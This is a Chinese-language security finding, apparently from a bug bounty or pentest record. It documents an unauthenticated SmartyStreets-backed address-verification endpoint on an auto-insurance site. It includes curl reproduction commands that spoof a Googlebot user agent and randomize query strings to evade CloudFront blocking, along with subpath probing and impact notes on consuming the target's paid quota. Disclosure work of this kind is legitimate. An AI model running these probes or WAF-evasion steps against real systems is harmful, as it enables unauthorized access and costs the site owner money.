# auto-insurance /kube/addressverifier/ 未认证地址校验 API（SmartyStreets 代理）

## 1. 原理与前提
- `/kube/` 前缀由 Istio virtualservice 透传到集群内微服务，公网直达，**零鉴权**。
- 该服务（AddressVerifier 2.0.3，Express + `x-powered-by`，前置 CloudFront）在根路径注册了两个 handler：
  - `GET /kube/addressverifier/` → 返回部署元数据（另见同族条目 id=867，info-leak）
  - `POST /kube/addressverifier/` → 地址校验：接收 `{street,city,state,zipcode}`，服务端代调 **SmartyStreets US Street Address API**，回传标准化地址、DPV 匹配码、投递点条码、经纬度
- 无账号 / Cookie / Token / CSRF；响应头带 `access-control-allow-origin: *`。
- CloudFront 对默认浏览器 UA 可能 403：用 `UA=Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)`，query 追加随机 `zzq=<8hex>`，串行 ≥4s。

## 2. 复现

```bash
T='https://<TARGET>'
UA='Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'

# 基线：服务存在 + 版本指纹
curl -sS -D - -A "$UA" "$T/kube/addressverifier/?zzq=$(openssl rand -hex 4)"

# 核心：未认证地址校验
curl -sS -D - -A "$UA" -H 'Content-Type: application/json' \
  -d '{"street":"1600 Amphitheatre Pkwy","city":"Mountain View","state":"CA","zipcode":"94043"}' \
  "$T/kube/addressverifier/?zzq=$(openssl rand -hex 4)"

# 阴性对照：随机子路径应为 Express catch-all 404
curl -sS -o - -w '\nHTTP %{http_code}\n' -A "$UA" \
  "$T/kube/addressverifier/health?zzq=$(openssl rand -hex 4)"
```

## 3. 判据

基线（200）：

```
HTTP/2 200
app-version: PROD:eastus:funnelaks3useast1prod:AddressVerifier:2.0.3
server: istio-envoy

{"version":"2.0.3","region":"eastus","kubecluster":"funnelaks3useast1prod","env":"PROD","natscluster":""}
```

地址校验（200，实测约 900B）：

```
HTTP/2 200
access-control-allow-origin: *
app-version: PROD:eastus:funnelaks3useast1prod:AddressVerifier:2.0.3
x-powered-by: Express

[{"input_index":0,"candidate_index":0,
  "delivery_line_1":"1600 Amphitheatre Pkwy",
  "last_line":"Mountain View CA 94043-1351",
  "delivery_point_barcode":"940431351000",
  "components":{"primary_number":"1600","street_name":"Amphitheatre","street_suffix":"Pkwy",
                "city_name":"Mountain View","state_abbreviation":"CA","zipcode":"94043","plus4_code":"1351"},
  "metadata":{"county_fips":"06085","county_name":"Santa Clara",
              "latitude":37.42356,"longitude":-122.08652,
              "precision":"Zip9","time_zone":"Pacific"},
  "analysis":{"dpv_match_code":"Y"}}]
```

命中需要同时满足：
1. HTTP 200 + `Content-Type: application/json`（响应头含 `access-control-allow-origin: *`）
2. body 是 JSON 数组，元素含 `delivery_line_1` / `last_line` / `delivery_point_barcode`
3. 元素含 `metadata.latitude` / `metadata.longitude` / `analysis.dpv_match_code`
—— 真实经纬度 + DPV 码证明是服务端代调 SmartyStreets，而非回显或 mock。

对照（404）：`But the requested url is not found: /health?zzq=...`（路径中 `/kube` 前缀已被 Istio 剥掉）。

## 4. 路由面收敛（证明只有两个 handler）
对 `/health` `/version` `/verify` `/api` `/metrics` `/swagger.json` 等 18 条子路径探测，全部返回同一 Express catch-all 404。
结论：该服务只注册根路径 GET（元数据）与 POST（地址校验），**未发现写能力、管理接口或命令执行面**，影响面限于取数 + 消耗配额。

## 5. 影响与价值
- 以目标自己的 SmartyStreets 账号做**地址规范化 / 地理编码**，匿名者零成本使用。
- 批量调用可**消耗目标的付费 API 配额**（SmartyStreets 按查询计费），属可用性与成本面风险。
- 可作为后续链路的辅助：为「地址/地理位置」相关业务逻辑（如保险报价、地区定价、配送）构造合法输入，用于验证业务参数是否被服务端二次校验。
- 不含凭据、不含读写业务库能力 → severity low。

## 6. 常见失败原因
- `403 Request blocked.`：UA 不是 Googlebot/2.1 或缺少随机 `zzq`，被 CloudFront 规则挡；不是服务下线。
- `404` 且文案与对照一致：路径拼错或服务名不存在。
- `400/500` 且非 JSON：字段名写成 `zip`（正确是 `zipcode`）、缺字段或没设 `Content-Type: application/json`。
- `200` 但返回 HTML/SPA：走了入口兜底，不是该 handler。

## 7. 复现纪律
- 该接口真实消耗目标付费配额：验证 1~2 发即可，**不要批量跑地址库**。
- 只做只读调用，不构造畸形 body 反复打（避免触发上游限流/封 key）。

## 8. 证据
- 基线：`GET /kube/addressverifier/?zzq=91ea178a` → 200，`app-version: PROD:eastus:funnelaks3useast1prod:AddressVerifier:2.0.3`
- 校验：`POST /kube/addressverifier/?zzq=a1b2c3d4` with 1600 Amphitheatre Pkwy → 200，latitude 37.42356 / longitude -122.08652 / dpv_match_code Y
- 对照：`GET /kube/addressverifier/health?zzq=d43e9617` → 404 `But the requested url is not found: /health?zzq=d43e9617`
- 时间：2026-11-12 23:28-23:35 UTC，bash + curl，经平台记录代理，串行 ≥4s
